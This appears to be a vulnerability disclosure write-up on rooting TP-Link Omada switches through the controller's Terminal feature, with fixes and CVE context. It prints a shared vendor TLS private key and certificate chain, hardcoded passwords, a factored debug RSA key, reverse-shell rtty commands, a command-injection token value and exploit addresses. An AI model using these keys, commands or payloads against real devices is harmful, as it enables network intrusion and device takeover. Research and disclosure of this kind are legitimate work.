# TL-SG2210MP v1 — path to a root shell on stock firmware

Target: TP-Link TL-SG2210MP v1.0, firmware 1.0.9 Build 20240115 Rel.72847, managed by Omada Software Controller 5.15.24.19. All work was done on a switch the author owns, on the author's own LAN, with the author's own controller install. Proof of concept: [`../poc/`](../poc/). The CLI debug levels (issues 5 and 6) are covered in more depth in [`cli-debug.md`](cli-debug.md).

## Summary

Stock firmware serves SSH and telnet, but both log in to TP-Link's CLI, not a Linux shell (the CLI's hidden `bash` command needs privilege level 55, which no account can reach). The console getty is commented out in `/etc/inittab`, and the serial header offers only the `tplink>` boot menu and kernel output. The only Linux shell is the Omada controller's **Terminal** feature, which is a vendor feature, not a bug: the controller sends a `terminalSetting` config object, and the switch answers it by running an [rtty](https://github.com/zhaojh329/rtty) client that dials back to the controller and serves `/bin/sh` **as root with no authentication**. The reverse channel is TLS with the client pinned to TP-Link's own root CA, so the session cannot simply be redirected to a server of your own.

That pinning is defeated because **the controller's rtty server identity — certificate chain and private key — is a build-time constant embedded in the controller software, identical in every Omada install, protected only by two passwords recoverable from the same jar.** With it, a local `rttys` instance presents the chain the firmware pins, the switch accepts it, and its command API runs commands on the switch as root, bypassing the TP-Link CLI login shell entirely.

The same identity also terminates the **management** channel's TLS — `ecs` pins the identical anchor with `SSL_VERIFY_PEER` and checks no hostname — but ECSP adds a check above TLS that the certificate does not satisfy: every connection requires a `device verify` response carrying a hash of the device's own admin username and password. So the key impersonates a controller's transport, not its authority; see step 5.

The result on the author's unit: a persistent root shell, a full seven-partition MTD backup, and live hardware data (SPI flash part, kernel build, u-boot environment, PoE controller I2C addresses) that no other route could produce. That data is what made the OpenWrt port possible without opening the case.

## The chain, step by step

### 1. The device side: `terminalSetting` → `rtty -f root`

Verified by static analysis of `usrImage/app/sbin/core` and `ecs` from the 1.0.9 image (radare2 + r2ghidra). Addresses are vaddrs in `core` unless another binary (`ecs`, `cli_server`) is named.

`ecs` registers the config key `terminalSetting` (`ecsSysTerminalFuncReg` → `ecsSysTerminal`) and dispatches to `imi_ecsSysTerminal` at `0xd8a51c`, which builds and runs, via `system()` at `0xd8a8c4` / `0xd8a930`:

```
rtty -I <device-mac> -h <controller-ip> -p <port> -t <token> -i <heartbeat> [-s] -f root &
```

The JSON is `terminalSetting: {enable, token, port, heartbeatFrequency, SSL: {enable}}`. The host is not in the JSON — it is the peer address of the ECS session, i.e. whichever host the switch believes is its controller. `enable: false` makes the firmware `kill -9` the client.

Two properties make this a root shell rather than a CLI session:

- `-f root` is rtty's "skip the second login authentication" flag; it execs `login -f root`.
- `/etc/shadow` has an **empty root password** anyway, so even the login path is open.

A survey of every `system()` call site across `core`, `cli_server`, `httpd`, the daemons and all of `usrImage/lib` (MIPS GOT-slot scan) found `imi_ecsSysTerminal` to be the **only** one that builds a command from externally supplied input. Everything else uses fixed strings or internal integers. That is why this is the path: there is no better one.

### 2. The obstacle: the rtty client pins TP-Link's root CA

Standing up `rttys` and redirecting the switch's dial-out with a firewalld rich rule (`192.168.1.101:29816 → 29899`) proves the mechanism immediately — opening Terminal in the controller makes the switch connect to our listener. It then closes the connection without sending its register message:

```
new device '192.168.1.101:50945' connected
read register msg fail: EOF
```

- A raw capture shows a well-formed TLS 1.2 ClientHello with SNI, so the client does speak TLS.
- Terminating TLS with a certificate signed by the CA shipped *in the firmware* (`C=HK, CN=SMB`, key at `usrImage/data/ca.key`) makes the handshake **succeed** — `TLSv1.2 ECDHE-RSA-AES256-GCM-SHA384` — and the client still closes with zero bytes sent. The client completes the handshake and only then checks the verify result (`SSL_get_verify_result`, OpenSSL 1.0.0).
- Cause: the firmware ships `usrImage/app/sbin/2048_newroot.cer` = `CN=tp-link-CA`, and a real controller's rtty listener presents `CN=localhost` ← `TP-LINK CA P1` ← `tp-link-CA`. The client is pinned to that root: `/usr/bin/rtty` (rtty 8.1.0, in the kernel's built-in initramfs) has `/tplink/exe/app/sbin/2048_newroot.cer` compiled in as its default `--cacert`, so the invocation needs no `-C` flag.

### 3. The vendor-side finding: the controller's server identity is a shared build-time constant

`RttyNettyTcpServer` takes `ssl-cert`, `ssl-cert-pwd`, `ssl-keystore` and `ssl-keystore-pwd` as plain parameters. In `device-gateway-port-local-5.15.24.19.jar`, class `com.tplink.smb.omada.device.gateway.a` supplies them as encrypted literals (`nJvGN58W7YhR16dfOTe/Kg==`, `AErOp+t+jvKQ70vhvR2xag==`) decrypted by `com.tplink.smb.omada.common.util.b.b.e()`.

Rather than reverse that routine, call it reflectively against the controller's own classpath (`Dec.java` in the PoC): the passwords are **`smbSDN415`** (certificate) and **`sNetty`** (keystore).

The certificate is **not a file**. `com.tplink.smb.omada.device.gateway.a$a.b()` returns a 3744-byte obfuscated string that MIME-base64-decodes to a PKCS#12. That is why a scan of the container filesystem and all 532 jars never found anything referencing it — the `ssl/server.p12` jar resource is an unused decoy. Opened with `smbSDN415`, the blob holds `O=TP-Link, OU=TP-Link, CN=localhost` ← `TP-LINK CA P1` ← `tp-link-CA` **together with its private key** — exactly the chain the firmware pins.

Three things follow:

1. The identity is a property of the *software*, not of an install. Every Omada Software Controller of this version ships the same key.
2. The protection is obfuscation plus two constants recoverable from the same artifact, which is encoding, not a secret.
3. Anything that can get an Omada device to dial it can terminate that device's management-side TLS as a trusted controller.

The extracted identity, as shipped in Omada Software Controller 5.15.24.19 (also in the PoC as `real.chain` and `real.key`). Leaf SHA-256 fingerprint `CA:01:7D:70:0C:DF:83:DE:6C:D5:1B:BD:2A:65:BC:FB:49:C7:F2:ED:E1:7C:B0:47:47:79:AB:55:D3:6A:2B:C2`, valid 2021-04-27 to 2051-04-20; SHA-256 of the public key (SPKI DER) `85253936901e4f365e6ec247078e48d1a234ae49b6d699209a358b373d8a1159`.

Chain (`O=TP-Link, OU=TP-Link, CN=localhost`, then its issuer `TP-LINK CA P1`; the root `tp-link-CA` is the anchor in the firmware):

```
-----BEGIN CERTIFICATE-----
MIIELzCCAxegAwIBAgITZAAAAMhuBCvy3shxPwABAAAAyDANBgkqhkiG9w0BAQsF
ADBaMRIwEAYKCZImiZPyLGQBGRYCY24xEzARBgoJkiaJk/IsZAEZFgNjb20xFzAV
BgoJkiaJk/IsZAEZFgd0cC1saW5rMRYwFAYDVQQDEw1UUC1MSU5LIENBIFAxMCAX
DTIxMDQyNzA4Mjk0OVoYDzIwNTEwNDIwMDgyOTQ5WjA4MRAwDgYDVQQKEwdUUC1M
aW5rMRAwDgYDVQQLEwdUUC1MaW5rMRIwEAYDVQQDEwlsb2NhbGhvc3QwggEiMA0G
CSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDk/3qvVp5tITKAgOgk1tgIHxhCNMyc
lO+H3X5oE9PGxZvZtVywdjt1tRri1Qi5RKMAXUFou/CRsNRg+lUH5a4f8ZvZAzGZ
ve/T0s6Uu3HKERuXHx6PAfryPE3Vm31U0brB+HNJB6LkQWmr4jRqlwf4ASMAmbzY
SWKQwvjptrUfXFLDgFeJLxeA91q2ospdBSR0zM8MOUNtt1Lxzc8xvW7nnHVmmpr8
YDyhWwA8eDdbysgoHVEORpP3j81CC7NJqPYul/65sAcVRafIoeie7UaSTwg/kGp/
KJVKnn0Bp/EGYfmwYvjSLuBcrO1rEbyK/Qa6AnJTJssU3CDIlHL9H4IhAgMBAAGj
ggEMMIIBCDAdBgNVHQ4EFgQUpW1UaIlcLYLePw/GNP5XrmBKqEUwHwYDVR0jBBgw
FoAUVQi1z4hvsNPAlOf6v6KN9JRW0l4wRwYDVR0fBEAwPjA8oDqgOIY2aHR0cDov
L3RwY3JsLnRwLWxpbmsuY29tLmNuL2NlcnRkYXRhL1RQLUxJTktfQ0FfUDEuY3Js
MA4GA1UdDwEB/wQEAwIFoDA7BgkrBgEEAYI3FQcELjAsBiQrBgEEAYI3FQiGqZs+
hOrtfobFlQG3hESHxKBwR/CENIOvxTYCAWQCAQ0wEwYDVR0lBAwwCgYIKwYBBQUH
AwEwGwYJKwYBBAGCNxUKBA4wDDAKBggrBgEFBQcDATANBgkqhkiG9w0BAQsFAAOC
AQEAVJzfJzpTrMc+U5furGneXUCFKoR2NKvQIyfF3qZlSpjYnmZpeBkREDVo/6MF
7XDt0W4BOx7mXGpfNqMJkM7RNdex8e0bfeFv679U6vlwbEUWV+YAwstt6cHFklNI
WJF9f8j8bsqJzDvKzjedJT67ul9KFUi/PC83dcOBsVHDKjZ0Nf+MaMAl10WKDdEI
pcIhUc+HzBdS09ScFAThe+NZ7BL7s85EFPxL2j3BiGWoe8QEDQdXOobETkVmjYjx
26UQ+iJC4WFYwe5zquafHnR8hqxmMafc5TlhFDVJ45Noq7i/5JV+AzqXbHoZWsLT
ngbgR9K7auaf3XCk6/ZeQ6JUsw==
-----END CERTIFICATE-----
-----BEGIN CERTIFICATE-----
MIID+DCCAuCgAwIBAgITdAAAAAdZrje7ktFgcAAAAAAABzANBgkqhkiG9w0BAQsF
ADAVMRMwEQYDVQQDEwp0cC1saW5rLUNBMCAXDTIwMDUxOTA5MjEwMloYDzIwNjgw
MTE5MDgzNzUyWjBaMRIwEAYKCZImiZPyLGQBGRYCY24xEzARBgoJkiaJk/IsZAEZ
FgNjb20xFzAVBgoJkiaJk/IsZAEZFgd0cC1saW5rMRYwFAYDVQQDEw1UUC1MSU5L
IENBIFAxMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAv4DMrSRNtjjt
P+1swNtCCthsOCiyy4+v5fFilnP5GPFbTgiOjUA1SMmWqrhDCHG8ZC2HrCIm7/Oj
O41M7IHbr0HHwMOrm4rkeucvuCu1Hmrh47L0YK872aWTlMcqL2Lt2sJJpl7kZhH0
LVWlYPQSXRgOZE6I+UsgUfksf4H7lH1mReYjTa8uzQJzN14IrCUzMc6lAZxMR/fr
zQ2hXbn4P+hGDBtw2k8Zj5rZJm6ALTpe/JGiR04ocOqRhldJYYoijhfqcpp7racT
tbo4wrz4dpfmZQv1K7ZOkAi79lEjTFE6OiSMJAkxL3ObOB3h7qkcjlb9xXgpGWJQ
ylLhFNHnzQIDAQABo4H5MIH2MBAGCSsGAQQBgjcVAQQDAgEBMCMGCSsGAQQBgjcV
AgQWBBRskYoxJ4QIQK+6xIr4syb5p3hJ+zAdBgNVHQ4EFgQUVQi1z4hvsNPAlOf6
v6KN9JRW0l4wGQYJKwYBBAGCNxQCBAweCgBTAHUAYgBDAEEwCwYDVR0PBAQDAgGG
MA8GA1UdEwEB/wQFMAMBAf8wHwYDVR0jBBgwFoAUxu2iBRTsef5iNnsADVhMJDQW
i6kwRAYDVR0fBD0wOzA5oDegNYYzaHR0cDovL3RwY3JsLnRwLWxpbmsuY29tLmNu
L2NlcnRkYXRhL3RwLWxpbmstQ0EuY3JsMA0GCSqGSIb3DQEBCwUAA4IBAQArzgXJ
ZORRDC3hSu0zoAWWn4bUaXy+1K2fbkkfceJc1yQUnx7WhVOtPiuCFYp5qraSUVHk
vFVFEUY2Jhdk1uP7lXQuU81XuCisMA2VoNcOL9blVyturewyN8YWmWhptjeYKEPy
SEUUTTkKjqdsWFwxqyDrwom70Ev+TOZfyF8O8IQCoj1Lv0wcEE1B+HGdVboitJUA
f4+tJg8bqahrZrFMSTVttuRxkIYupPlhFhY880/ptuUy2taRkhDP2717dUdB9KsQ
/xeRvYXgPbK1o4esNjmftMcziWanTLTT/DwQv/8j8J32gGojNtuX8NzYfqx8gxMQ
RUH9G1c+dc3etM0K
-----END CERTIFICATE-----
```

Private key (2048-bit RSA, PKCS#8):

```
-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQDk/3qvVp5tITKA
gOgk1tgIHxhCNMyclO+H3X5oE9PGxZvZtVywdjt1tRri1Qi5RKMAXUFou/CRsNRg
+lUH5a4f8ZvZAzGZve/T0s6Uu3HKERuXHx6PAfryPE3Vm31U0brB+HNJB6LkQWmr
4jRqlwf4ASMAmbzYSWKQwvjptrUfXFLDgFeJLxeA91q2ospdBSR0zM8MOUNtt1Lx
zc8xvW7nnHVmmpr8YDyhWwA8eDdbysgoHVEORpP3j81CC7NJqPYul/65sAcVRafI
oeie7UaSTwg/kGp/KJVKnn0Bp/EGYfmwYvjSLuBcrO1rEbyK/Qa6AnJTJssU3CDI
lHL9H4IhAgMBAAECggEAU83raB+a+vUbNkv2qQS3KsG2bwRDnUokHuTATfZzmlrX
HmVw9mNOf1U38atk9ehYftmiBmJBOBAuqQ7z71/uyWHyVwkELe+ExVBwqZ2vlvOL
1VJeLJfc7qmDEplE1LWsUzBJgIB67G3D7lNqO1fqYqiH1sBsi/rPR4sS7PUgc8j0
Ur3coIt1eSQQkAS3lvocVfnI4vinLnOsjxqR1XqK/VW5YAhR+BPB+2K5sVZvXluU
HT/inuihtcoWggHBCt5Jnox7zkZvxyewNtCTVTbPTAzUyKHEqtltUSz8NukyESq4
8b33bo6Ii/IAZKOKYUOvzwZKxK7NI9pqeUcZz2eAAQKBgQD+R7QE011iAWtaNV6W
/J1mpE5B3FshiDm8riYq0rLWnzd6JG1hwut0+7It3IROFBOQYwIksTqvhRMBzNGf
9sQ6pGNhs8gNPyw+leAPJKYU+zaFqecxEnTr0EqqlXG114LG63+WGgA93jboGtGh
XBFHpxDj8Uu4ZzFhCrGNcM+5QQKBgQDmi/+8GUxD4U1kiet8ARdwcy7PJJRq6igU
RUlceN4v2hAILScN14mtspaqMrHPyF4LRdT73+o98/vlHd6s5Dwf0mFrClKQUdXf
vGXcfWon00B2vhDquxxDaKCHwAHgY1X0IWCj/qaeHNUvQS4DkHUK3yHIVJp/m6eF
ow6VYfGw4QKBgBKUwMXdgCRqQCL+ZWQZH5NhjEppxMsFflqYSzez39epGM+3G7sa
GESbI+EQDSb7dpaFdaGixcwPqFzoT6Ulzh8O5ig8j/DP3fbQ0ueoYO6FkO1hhgBi
/eJBfUNL2lxUXD0W9mLMkZnzxAVf+FOXO7gFsElH16Wo/MW/l0vjo3pBAoGAN3DT
PtiWjnxPsC26g0d/63rHdujFCDDnEnjW+3XVeIxn7o9tJNcANNUNhkBKojz84Jka
breaDOvvV1mngswf6UceRi9lS29ijzsvA6blME6M4gEy8D+uvEcc04hI6zz4Ho0o
QEesqbklSwfRmOnUO5kM9q/ht24nCuv7RdEX3gECgYEA6vhWwjf75VnVNRVF9zeT
ul2h8WJ0GLYtYbCLr+NLZQZi43NPdqrNgPO9RXerekzMmDNKveKMia4PcL0LqaTr
Okayaz0SZxlNEFSUhhs0ILyOFYKq35f9EEhmpiTc2vUJcJC1WDjIZ688XbIDalEd
cH1mGx62GOP8DlePQ6lcoR4=
-----END PRIVATE KEY-----
```

### 4. Root, and then persistence without the controller

Serving the extracted chain and key:

```
rttys run --addr-dev :29899 --addr-user 127.0.0.1:5913 --ssl-cert real.chain --ssl-key real.key
```

**Use rttys 4.1.1, not 5.x.** 5.x changed the command framing; the device speaks the older shape and misparses it, echoing the first parameter back as the token. With 4.1.1, `POST /cmd/<id>` runs commands through `execvp` — bypassing root's CLI login shell — and returns base64 stdout.

The controller is needed only to deliver the first `terminalSetting`. Once a command runs, the switch can start its own client, which survives the controller going away:

```
/usr/bin/rtty -I SWA -h <your-ip> -p 29816 -t <32-hex-token> -i 5 -f root -a -s
```

Port 29816 is the controller's rtty port, so this relies on the same redirect to `rttys` on 29899 (or `rttys` listening on 29816 itself).

Argument order and values matter, and cost several attempts:

- The token must be exactly 32 hex characters; a word makes rtty print usage and exit.
- `-a` (auto-reconnect) must precede `-s`, as `-f root -a -s`. Without `-a` the session is one-shot, and a command that kills the client leaves no way back in if the controller is already stopped.
- `-i 10` gets reaped by rttys 4.1.1 ("Inactive 3 times, now kill it"); `-i 5` stays up. `-i 3` is below the client minimum.

This does **not** survive a reboot — that would need a flash write, which was not attempted.

Channel limits worth knowing before relying on it: stdout is handled as a NUL-terminated string, so raw binary truncates at the first zero byte, and the `/cmd` response caps around 44 KB of base64, so about 32 KB of text output. Anything longer comes back short, silently. For binary data encoded on the device that means about 24 KB of raw data per command. Flash dumps must be text-encoded on the device (`busybox uuencode -m`) in chunks with per-chunk length checks and `md5sum` verification. The first backup attempt produced mismatching sums for exactly this reason.

### 5. The management channel: same trust anchor, but a second gate

The rtty channel is not the only thing that identity opens. `ecs`, the daemon that speaks the device-management protocol (ECSP) to the controller, builds its TLS client in `_ecs_buildSslWithCa` (`0x459168`) and sets up verification like this:

```
TLSv1_2_client_method()
SSL_CTX_new()
SSL_CTX_load_verify_locations(ctx, caFile, caPath)
SSL_CTX_set_cipher_list(ctx, "kEECDH:!AES256:!aNULL:!aECDSA:!eNULL:!RC4:!3DES:!SHA:@STRENGTH")
SSL_new(); SSL_set_fd(); SSL_set_connect_state()
needCA = (g_ecs_data[0x2db0] == 1)
SSL_set_verify(ssl, needCA ? SSL_VERIFY_PEER : SSL_VERIFY_NONE, needCA ? _ecs_verifySsl : NULL)
```

`ECS_buildSsl` (`0x459ea8`) walks a list of CA files and retries each in turn. Both the list and the flag are set in exactly one place, `ecs`'s own init path, with no condition:

```
ecs_addCaFile("/tplink/exe/app/sbin/2048_newroot.cer")
ecs_setNeedCAVerify(1)                 # addiu a0, zero, 1
```

`ecs_setNeedCAVerify` (`0x428354`) has a single caller in the firmware, that one, so the management channel always runs with `SSL_VERIFY_PEER` and a real callback — `_ecs_verifySsl` (`0x458cb4`) returns 0 on verification failure, and the handshake fails. **So the management channel is pinned to the same single anchor as rtty: `tp-link-CA`.** There is no second CA, no per-install trust, and no hostname check (no `X509_VERIFY_PARAM_set1_host` or `SSL_set1_host` anywhere in the binary), so a certificate under that root is accepted for any address. The extracted `CN=localhost` chain satisfies it.

That answers the TLS half. But ECSP then performs its own check, above TLS, and it is the one that matters. In `_readParsePreConnectInfoRsp` (`0x44aa00`) the device negotiates the protocol version and sends a **device verify** message (`ECS_build_device_verify_js_v2`, `0x439044`) on every connection — both branches of that handler send it, so it cannot be skipped by version negotiation. The response is parsed by `_readParseDevVerifyRsp` (`0x44b714`), and this is the whole gate:

```
auth = cJSON_GetObjectItem(body, "auth")
strncpy(received, auth->valuestring, 0x40)          # 64 hex chars
ECS_getDevVerifyHashWithUuid(sess, 3, computed, 0x40)
strncmp(received, computed, 0x40)                    # must be 0
```

`ECS_getDevVerifyHashWithUuid` (`0x4388e4`) builds `computed` from the device's **own account string**, fetched through the registered `ACT_FUNC_GET_ACCT_STR` callback (`ecs_get_usrPwdStr`; the log strings are "get valid user pwd str fail", "Get user %s pwd md5 string failed", "user name connect pwd %s"), hashed with `SHA256` twice and hex-encoded, keyed with the session's `randomKeyForSystemVerify` nonce. A mismatch logs "device verify failed, directly jump to disc state" and the session is torn down.

In other words, the management channel asks the controller to prove that it knows **the username and password of the device's own admin account**. The TLS identity alone does not get past it. (The hardcoded 1024-bit RSA public key in `ECS_get_public_key` and the `ECS_verify_rsa_sign` / `ECS_rsa_*` helpers are exported API with no call site on the handshake path traced here — nothing else in the firmware links them — so they are not a third gate on session admission.)

## What this does and does not give an attacker

**Does:** full root on a TL-SG2210MP (and, by the same firmware path, the rest of the Omada "Software-Defined Switching" line) that is adopted by, or can be made to talk to, a controller you control. Root means the flash, the configuration, the credentials in it, and arbitrary code on a device that sits in the middle of the network.

**Does not:** root a switch in the wild on its own. The switch runs the rtty client only in response to a `terminalSetting` from the host it currently believes is its controller. The extracted key lets you *be* a controller's endpoint; it does not, by itself, make an adopted device point at you.

**What the shared key adds, case by case.** Root through Terminal is available to whoever operates the switch's controller. The question for issue 1 is what the key gives someone who doesn't.

- **Physical or LAN access to an adopted switch, without getting between it and its controller: nothing.** `ecs` pins the same `tp-link-CA` anchor with `SSL_VERIFY_PEER` and no hostname check, so the extracted chain completes the management channel's TLS too (step 5). Above TLS, though, every ECSP connection needs a `device verify` response whose `auth` field is a hash of the device's own admin username and password, keyed with a per-session random. Without those credentials an impostor gets a finished handshake and then a disconnect.
- **Physical access plus a factory reset: the key isn't needed.** A reset device carries the default credentials, so any Omada controller (a free download) can adopt it, and Terminal then gives root. The key adds nothing over adopting the device yourself.
- **A position on the path between the controller and an adopted switch: this is where the key matters.** On-path means ARP spoofing on the management LAN, or anywhere along the route when a site is managed remotely or from the cloud, where that route crosses the internet. With the key, an attacker can pose as the controller toward the switch and as the switch toward the real controller. The likely chain:
  1. Relay the `device verify` exchange in both directions. The real switch answers the real controller's challenge, so the attacker never needs the password.
  2. Once the switch is in the managed state, inject a `terminalSetting` toward it.
  3. The switch dials its rtty client back to the "controller" address, which the attacker also intercepts, and terminates with the same key (step 3). Result: root on an adopted switch, with no credentials and no physical access.

  Even without injecting anything, sitting in the middle exposes every `device verify` exchange (the session random and the keyed hash) to an offline guess at the device password. That password is normally shared by every device in the site. It also exposes whatever the controller sends inside the channel. Whether that includes credentials, for example at adoption, has not been checked.

**Severity, restated.** The shared key turns "on the path between controller and device" into "can impersonate the controller to every device that trusts `tp-link-CA`". If the relay-and-inject chain holds, that is root on adopted switches from a network position alone. It is not "physical access gets root".

**Not tested end to end.** This is a reading of the firmware, not a run of an impostor or relaying controller. Nothing was sent to a device, and the unit runs OpenWrt now. The open point is step 2: it holds only if ECSP doesn't bind later messages to the device credentials, for example through a session key derived from the `device verify` hash. That part of `ecs` hasn't been read. The TLS acceptance, the absence of a hostname check, and the gate's location and inputs are established; whether relaying gets past the gate is not.

Secondary, independent of all of the above: `token` is pasted **unquoted** into `system()`, so a controller sending `x;telnetd -l /bin/sh -p 2323;` as the token gets a shell by command injection rather than through rtty. That needs a modified controller, so it adds nothing when Terminal already works, but it is a real injection in the firmware and belongs in any report.

## Scope: how many devices

Estimated from the one 1.0.9 image already in hand (`TL-SG2210MP(UN)_V1_1.0.9 Build 20240115`), without pulling other firmware. Confidence falls with each tier.

**1. Confirmed: TL-SG2210MP v1, firmware 1.0.9.** Read in disassembly, and the root shell was obtained on the unit.

**2. High confidence: every model this image is built for, 25 hardware profiles.** The image is a multi-model build. The initramfs's `/etc/productId_map.json` maps 25 product IDs to board profiles, and `usrImage/data/` carries a `switch_<model>.tp` file for each:

- SG2008 v3 and v4, SG2008P v1, v2 and v3, SG2016P v1
- SG2210P v3, v4 and v5, SG2210MP v1, v2, v3 and v4
- SG2218 v1, SG2218P v1
- SG2428P v1, v2, v4 and v5, SL2428P v4, v5 and v6
- SG3210 v3, SG3428 v1, SG3428MP v1

That is 12 model names, mostly the Omada SG2000 line plus three SG3000 models. Each has its own `sw_version` in the map, so TP-Link builds each one's release from this same tree. Neither part of the root path depends on the model: the empty root password in the initramfs `/etc/shadow`, and `imi_ecsSysTerminal` building `rtty … -f root` in the shared `core`. Caveats: the release has to be new enough to support the controller's Terminal feature (controller 5.9 or later), and a model whose current release is older or newer than 1.0.9's tree may differ. To confirm, check one or two other models' latest images with a single `grep -a -- '-f root'` on `core`.

**3. Plausible, not checked: the rest of the codebase.** `core` has board structs for 38 names. Besides the 25 above, these are the older T-series names (T1500G-8T/10PS/10MPS, T1500-28PCT/28TC, T1600G-18TS/28TS v3/28PS v3, T2500G-10TS/10MPS, T2600G-18TS) and SG2428. It also carries PoE drivers (XS2184, TPS2388x, MP3924) and a Broadcom shell hook that this image's models never use. So the same `core` source is built for more hardware than this image ships to. Larger Omada switches (SG3452X, SX3000) are probably other builds of the same codebase: plausible, but nothing here shows it. Omada access points and gateways also speak ECSP and may implement `terminalSetting`; that is unknown, and their shells are a separate question.

**4. Controller side: every Omada controller install.** Issue 1 below, the shared rtty identity, is in the controller software itself, so every Software Controller install at 5.15 has it, and probably every version since Terminal was added. The OC200/OC300/OC400 hardware controllers and Omada Central run the same device-gateway code (inferred, not checked).

**In short:** confirmed on one model and version. A strong inference covers the 25 hardware profiles shipped by the same multi-model image (list above). The codebase plausibly reaches further, to the 38 boards in `core` and possibly other Omada switch builds. The controller issue applies to every install. TP-Link can settle the full list from its own build matrix.

## Prior art: what is already public (checked 2026-12-15)

Forescout's Omada zero-touch-provisioning research (August 2026; TP-Link advisories at support.omadanetworks.com documents 130626 and 130627) already covers the controller-identity part of this:

- **CVE-2025-15628** (CVSS 4.0 8.2, CWE-798, published 2026-08-03): "Version 2 of the Omada protocol relies on a hard-coded TLS server certificate and corresponding private key", the `localhost` certificate. This is **issue 1 below**. NVD's configuration list names `omada_sg2210mp_firmware` and `omada_sg2428p_firmware` among 112 products.
- **CVE-2025-9291**: client devices don't adequately check the controller certificate's name. This is the missing hostname check.
- **CVE-2025-15627** and **CVE-2025-15629**: the protocol v1 equivalents (a hard-coded key, and an RC4 session key with low entropy).
- **CVE-2025-15544**, **CVE-2025-9290** and **CVE-2025-15631**: credential recovery from the protocol. Respectively: weakly hashed site credentials at adoption, static credential hashes, and passwords stored as unsalted MD5. These cover the offline-guessing point in "What the shared key adds". FSCT-2025-0008 (no CVE) covers adoption challenges signed with default credentials, the factory-default case.

None of the public material mentions the parts that are specific to this write-up: the Terminal feature launching `rtty … -f root` against an empty root password (issue 2), `_ecs_verifySsl` accepting expired and not-yet-valid certificates (issue 3), or the unquoted `token` in `imi_ecsSysTerminal` (issue 4). Forescout's root-code-execution chain goes through gateway CVEs (CVE-2025-7850/7851), not through Terminal.

**Relation to this write-up.** Issue 1 below is CVE-2025-15628 (plus CVE-2025-9291) and is listed for context, not as a new finding: Terminal is what turns it into root on switches. Issues 2-7 are not in that material. The prior-art check covered the Omada advisories and Forescout's research only; reports of a shared HTTPS key (issue 7) in other TP-Link products were not searched for. They were found on 1.0.9 (January 2024), which predates the August 2026 fixes; whether those fixes changed the Terminal path has not been checked, and neither advisory gives affected or fixed version numbers.

## Issues

1. **Hardcoded, install-independent TLS server identity in the Omada Software Controller.** The private key and chain for the device-facing rtty endpoint are embedded in `device-gateway-port-local-*.jar` as an obfuscated base64 PKCS#12, unlocked by two hardcoded passwords (`smbSDN415`, `sNetty`) in the same artifact. The identity is the same in every install, so one extraction works against every site, and devices pin only the shared vendor root (`2048_newroot.cer`) with no hostname check, on both the rtty channel and the ECSP management channel. Impact: anyone on the network path between a controller and its devices can impersonate the controller to those devices. Combined with a relay of the `device verify` exchange, this likely gives root on adopted devices through `terminalSetting` without their credentials (untested; see "What the shared key adds" above). Without a path position the key alone gives nothing. Fix: generate the device-gateway identity per install at first start, or at minimum per site, and pin devices to it (trust on first use at adoption) rather than to a shared vendor root.
2. **Unauthenticated root shell as a device feature.** The firmware answers `terminalSetting` with `rtty … -f root` against an empty root password. The only authentication in the chain is the controller channel itself. Fix: a real credential on the device side of the terminal session, and a non-empty root password.
3. **The ECSP certificate check ignores expiry.** `_ecs_verifySsl` (`ecs` 1.0.9, `0x458cb4`) treats X.509 errors 9 and 10 (`CERT_NOT_YET_VALID`, `CERT_HAS_EXPIRED`) as success — "verify expired, ignore error num %d" — and fails only on other errors. Combined with issue 1 this means the shared identity never stops being usable. Fix: fail on expiry, and if clock skew on a device without an RTC is the reason, bound the tolerance.
4. **Command injection in `imi_ecsSysTerminal`** (`core` 1.0.9, `0xd8a51c`): `token` reaches `system()` unquoted. Fix: validate the token as hex and use `exec*` rather than a shell.
5. **Hardcoded CLI debug password.** `enable` in `cli_server` (`fwcli_authCallBack`, `0x5467b0`) compares the entered password with the constant **`DebugPassword26508183`** (string at `0x5948e0`) before the normal enable-password check. A match sets the session to access level 30 (prompt suffix `%`), which unlocks `debug shell`, `debug shell authorized` and other hidden debug commands. It only prompts when an enable password is configured; an admin who can log in can set one (`enable password 0 <anything>`) and then type the constant as-is. Confirmed live on 1.0.9. Fix: remove the constant.
6. **Factorable 128-bit RSA key on the level-40 challenge.** `debug shell authorized` (`cli_shellAuth`, `0x545b30`) prints `Authorized code: <32 hex>`, six random letters encrypted with `RSA_NO_PADDING` under `/tplink/exe/data/verify_pub.key`, and grants level 40 for the right letters. I factored the challenge key in 0.6 seconds with standard tools (Python's sympy). The 128-bit modulus `0xcb0568da548cb0cb4532d6438e10d5a7` is 15976766420956698167 × 16890862905973195793, and with e = 65537 that gives the private key. [`../poc/cli-debug-auth.py`](../poc/cli-debug-auth.py) answers any challenge. Separately, the letters come from `srand(time(NULL))`, so the switch clock alone predicts them. Confirmed live on 1.0.9: code `11daa11f644dcffb608be17ec4b8fa83` decrypted to `ynwtlr`, and the switch answered `Password OK...`. Level 40 adds `debug serdes` (changes SerDes TX settings and can drop links) and assorted debug dumps. The real shell commands (`bash`, `rtk`, `bcm`) sit at level 55, which no code path sets, so 5 and 6 together do not give a Linux shell. Fix: drop the challenge or use a real key size and padding.
7. **Shared HTTPS private key.** `usrImage/data/ca.key` is a PEM RSA private key shipped in the firmware image, identical on every unit. It matches `ca.crt` (`C=HK, CN=SMB`, valid 2019-01-01 to 2038-12-27), which is the certificate the switch's web UI serves on port 443. Anyone with the firmware image can impersonate any of these switches' web UI to a browser that has accepted that certificate. The SSH host key is generated per device and is not affected. Fix: generate the HTTPS key per device at first boot.

## Other observations

Not vulnerabilities in their own right, or already public, but part of the same picture. All on firmware 1.0.9 unless stated otherwise.

- **CVE-2026-1668 is present and unpatched in 1.0.9.** `httpJsonPost` in `httpd` only checks `contentLength != 0` (the fix adds `< 0x20000`), and allocates `contentLength + 1`, which wraps to 0 at `0xFFFFFFFF`: a pre-auth heap out-of-bounds write via `POST /data/login.json` with `Content-Length: 4294967295`. `httpd` is a non-PIE MIPS32 BE executable (base 0x400000) with an executable stack and heap (no NX) and no stack canary, and the kernel has no ASLR. `GET /data/login.json` answering 501 shows the POST handler is live. The bug is public, with a published PoC for later versions (`tangrs/cve-2026-1668-poc`, written for rel72837); it was not exercised here. The 1.0.9 `httpd` dynsym addresses that PoC needs: `httpJsonPost` 0x445d24, `httpBlockRead` 0x43cf28, `memPoolAlloc` 0x44f66c.
